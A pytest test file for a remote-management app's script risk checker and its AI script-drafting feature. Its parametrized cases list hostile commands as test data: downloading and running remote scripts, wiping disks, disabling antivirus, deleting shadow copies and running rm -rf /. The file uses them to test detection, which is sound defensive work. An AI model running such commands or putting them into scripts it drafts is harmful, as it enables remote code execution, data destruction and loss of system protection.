"""Risk checks on scripts, and drafting a script with AI."""

from __future__ import annotations

import json
import time
from types import SimpleNamespace
from unittest.mock import AsyncMock

import pytest

from app.features.rmm import routes
from app.services import modules, rmm_script_draft, rmm_script_review


@pytest.fixture
def anyio_backend() -> str:
    return "asyncio"


@pytest.mark.parametrize("line,level,words", [
    ("iex ((New-Object Net.WebClient).DownloadString('https://x.example/a.ps1'))", "high", "internet"),
    ("curl -s https://x.example/a.sh | sudo bash", "high", "internet"),
    ("Clear-Disk -Number 1 -RemoveData", "high", "disk"),
    ("Set-MpPreference -DisableRealtimeMonitoring $true", "high", "protection"),
    ("vssadmin delete shadows /all /quiet", "high", "restore"),
    ('$password = "Summer2026!"', "high", "password"),
    ("Remove-Item C:\\Temp\\old -Recurse -Force", "warning", "folder"),
    ("rm -rf /var/tmp/build", "warning", "folder"),
    ("rm -rf /", "high", "everything"),
    ("Restart-Computer -Force", "warning", "restart"),
    ("net localgroup administrators kim /add", "warning", "admin"),
    ("reg delete HKLM\\Software\\Old /f", "warning", "registry"),
])
def test_risky_lines_are_named_with_their_line(line, level, words):
    found = rmm_script_review.review(f"Write-Host 'start'\n{line}\n")
    assert [(item["line"], item["level"]) for item in found] == [(2, level)]
    assert words in found[0]["text"].casefold()


@pytest.mark.parametrize("line", [
    "# Restart-Computer is not used here", "Get-ChildItem -Recurse", "$password = $env:PASSWORD", 'Password="{{password}}"', "REM shutdown",
    "Write-Host 'done'", "$token = Get-Token",
])
def test_harmless_lines_are_left_alone(line):
    assert rmm_script_review.review(line) == []


def test_long_and_repeated_lines_stay_quick():
    started = time.perf_counter()
    found = rmm_script_review.review("Remove-Item " * 20000 + "\n" + "Restart-Computer\n" * 500)
    assert time.perf_counter() - started < 1 and len(found) <= rmm_script_review.MAX_FINDINGS


@pytest.mark.anyio
async def test_a_draft_is_checked_and_never_saved(monkeypatch):
    answer = {"name": "Clear temp", "description": "Clears temp files", "content": "Remove-Item C:\\Temp -Recurse", "notes": ["Try it on one device"]}
    sent = []

    async def trigger(_slug, payload, **_kwargs):
        sent.append(payload)
        return {"status": "succeeded", "response": {"response": json.dumps(answer)}}

    monkeypatch.setattr(modules, "trigger_module", trigger)
    draft = await rmm_script_draft.write("Clear the temp folder", "powershell")
    assert draft["content"] == answer["content"] and draft["review"][0]["level"] == "warning"
    assert "PowerShell" in sent[0]["prompt"]
    with pytest.raises(rmm_script_draft.DraftUnavailable):
        await rmm_script_draft.write("Clear the temp folder", "cobol")


@pytest.mark.anyio
async def test_drafting_needs_permission_to_run_scripts(monkeypatch):
    context = AsyncMock(return_value=({"id": 1}, None, 2, True))
    monkeypatch.setattr(routes, "_context", context)
    monkeypatch.setattr(routes.audit_service, "record", AsyncMock())
    monkeypatch.setattr(rmm_script_draft, "write", AsyncMock(return_value={"name": "x", "review": []}))
    await routes.draft_script_api(routes.ScriptDraftRequest(request="Clear temp", language="powershell"), SimpleNamespace())
    assert context.await_args.kwargs == {"write": True, "api": True}


def test_the_pages_show_both():
    assert "script.review" in open("app/templates/rmm/_script_detail.html", encoding="utf-8").read()
    assert 'include "rmm/_draft_modal.html"' in open("app/templates/rmm/scripts.html", encoding="utf-8").read()
